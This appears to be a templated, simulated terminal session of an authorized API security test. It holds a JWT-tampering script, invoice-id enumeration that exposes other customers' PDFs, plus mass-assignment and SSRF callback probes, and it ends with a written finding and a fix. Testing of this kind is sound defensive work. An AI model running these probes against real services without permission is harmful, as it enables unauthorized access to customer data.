%title API test
%about testing a web API for broken access control
%group testing
%let id = int 10400 48800
%let api = https://api-test.@{dom}
%let jti = hex 16
%log api test @{api}, two test accounts
%cd ~/work/@{org}-api
$ mkdir -p work/@{org}-api && cd $_
$ curl -s @{api}/openapi.json | jq -r '.paths | to_entries[] | .key as $p | .value | keys[] | ascii_upcase + " " + $p'
%wait .3 .9
GET /v2/me
PATCH /v2/me
POST /v2/session
DELETE /v2/session
GET /v2/invoices
GET /v2/invoices/{id}
GET /v2/invoices/{id}/pdf
POST /v2/invoices/{id}/share
GET /v2/customers/{id}
GET /v2/exports
POST /v2/exports
GET /v2/internal/health
$ export A=$(curl -s @{api}/v2/session -d @alice.json -H 'content-type: application/json' | jq -r .token)
$ «export »B«=$(curl -s @{api}/v2/session -d @»bob«.json -H 'content-type: application/json' | jq -r .token)»
$ cut -d. -f1,2 <<< $A | tr . '\n' | base64 -di 2>/dev/null | jq -c
{"alg":"RS256","typ":"JWT","kid":"@{now %Y}-1"}
{"sub":"@{id}","tenant":"t-114","role":"user","iat":@{calc 1767000000 + id},"exp":@{calc 1767003600 + id},"jti":"@{jti}"}
%thought rs256, one hour. check the usual mistakes anyway
$ cat jwtcheck.py
import base64, json, os, sys, requests

def enc(o):
    return base64.urlsafe_b64encode(json.dumps(o).encode()).rstrip(b"=").decode()

url, tok = sys.argv[1], os.environ["A"]
h, p, s = tok.split(".")
dec = lambda x: json.loads(base64.urlsafe_b64decode(x + "=="))
cases = {
    "untouched": tok,
    "no signature": f"{h}.{p}.",
    "role changed": f"{h}.{enc({**dec(p), 'role': 'admin'})}.{s}",
    "expired": f"{h}.{enc({**dec(p), 'exp': 1})}.{s}",
}
for name, t in cases.items():
    r = requests.get(url, headers={"authorization": f"Bearer {t}"})
    print(f"{name:<14} {r.status_code}")
$ python3 jwtcheck.py @{api}/v2/me
%wait .4 1
untouched      @{green 200}
no signature   401
role changed   401
expired        401
%thought good. tokens are fine, now the objects
$ curl -s @{api}/v2/invoices -H "authorization: Bearer $A" | jq -c '.items[] | {id, customer, total}'
%let inv = int 88100 91400
{"id":@{inv},"customer":@{id},"total":"@{int 40 900}.@{int 10 99}"}
{"id":@{calc inv + 212},"customer":@{id},"total":"@{int 40 900}.@{int 10 99}"}
{"id":@{calc inv + 540},"customer":@{id},"total":"@{int 40 900}.@{int 10 99}"}
$ curl -s -o /dev/null -w '%{http_code}\n' @{api}/v2/invoices/@{inv} -H "authorization: Bearer $B"
403
$ «curl -s -o /dev/null -w '%{http_code}\n' @{api}/v2/invoices/@{inv}»/pdf« -H "authorization: Bearer $B"»
200
%thought there it is. the json is checked, the pdf is not
%think 3 7
$ curl -s @{api}/v2/invoices/@{inv}/pdf -H "authorization: Bearer $B" -o other.pdf && pdftotext -layout other.pdf - | head -12

   @{Org}                                         Invoice @{inv}

   Bill to
   Test Alice
   1 Example Street

   Description                         Qty      Amount
   Service plan, yearly                  1      @{int 100 800}.00
   Setup                                 1       75.00

$ cat > range.py
%+ import os, requests, time
%+ 
%+ s = requests.Session()
%+ s.headers["authorization"] = "Bearer " + os.environ["B"]
%+ seen = {}
%+ for i in range(@{calc inv - 20}, @{calc inv + 20}):
%+     r = s.get(f"@{api}/v2/invoices/{i}/pdf")
%+     seen[r.status_code] = seen.get(r.status_code, 0) + 1
%+     time.sleep(0.5)
%+ print(seen)
$ python3 range.py
%wait 21 25
{200: 38, 404: 2}
%thought numbers count up and there is no rate limit. stop here, that is proof enough
$ curl -s @{api}/v2/customers/@{calc id + 1} -H "authorization: Bearer $A"
{"error":"forbidden"}
$ curl -s -X PATCH @{api}/v2/me -H "authorization: Bearer $A" -H 'content-type: application/json' -d '{"name":"Alice T","role":"admin"}' | jq
{
  "id": @{id},
  "name": "Alice T",
  "role": "user",
  "tenant": "t-114"
}
%thought ignored, good
$ curl -s @{api}/v2/exports -H "authorization: Bearer $A" -H 'content-type: application/json' -d '{"format":"csv","callback":"https://hook.@{dom}/x"}' | jq
{
  "export": "@{uuid}",
  "status": "queued"
}
$ ssh hook.@{dom} tail -3 /var/log/nginx/access.log
%wait 1 3
@{net}.31 - - [@{now %d/%b/%Y:%H:%M:%S %z}] "POST /x HTTP/1.1" 204 0 "-" "exporter/2.4"
%thought it calls any url i give it. internal ones too?
$ curl -s @{api}/v2/exports -H "authorization: Bearer $A" -H 'content-type: application/json' -d '{"format":"csv","callback":"http://127.0.0.1:9000/"}' | jq -c
{"error":"callback host not allowed"}
$ curl -s @{api}/v2/exports -H "authorization: Bearer $A" -H 'content-type: application/json' -d '{"format":"csv","callback":"http://@{net}.31:9000/"}' | jq -c
{"error":"callback host not allowed"}
$ curl -sI @{api}/v2/me -H "authorization: Bearer $A" | grep -iE 'cache|strict|content-type|ratelimit'
cache-control: no-store
content-type: application/json
strict-transport-security: max-age=31536000
%notes
HIGH  /v2/invoices/{id}/pdf does not check the owner. 38 of 40 ids readable with the other account
      cause is probably a separate pdf handler that skips the policy call
MED   no rate limit on reads, ids count up
LOW   export callback accepts any public host
OK    jwt handling, mass assignment, internal addresses in callback
%end
%vim finding-01.md
# Invoices of other customers can be downloaded

Severity: high

Any logged-in user can download the PDF of any invoice, by changing the
number in the address. The normal invoice page does check who is asking.
The PDF version does not.

## Steps

1. Log in as customer A and note the number of an invoice.
2. Log in as customer B.
3. GET /v2/invoices/<number of A>/pdf returns the file.

## Fix

Use the same ownership check in the PDF handler as in the JSON handler.
Add a test with two accounts for every route that takes an id. Random ids
would help, but do not replace the check.

Found with test accounts only. No customer data was kept.
%end
$ shred -u other.pdf && ls
alice.json  bob.json  finding-01.md  jwtcheck.py  notes.md  range.py
%shownotes
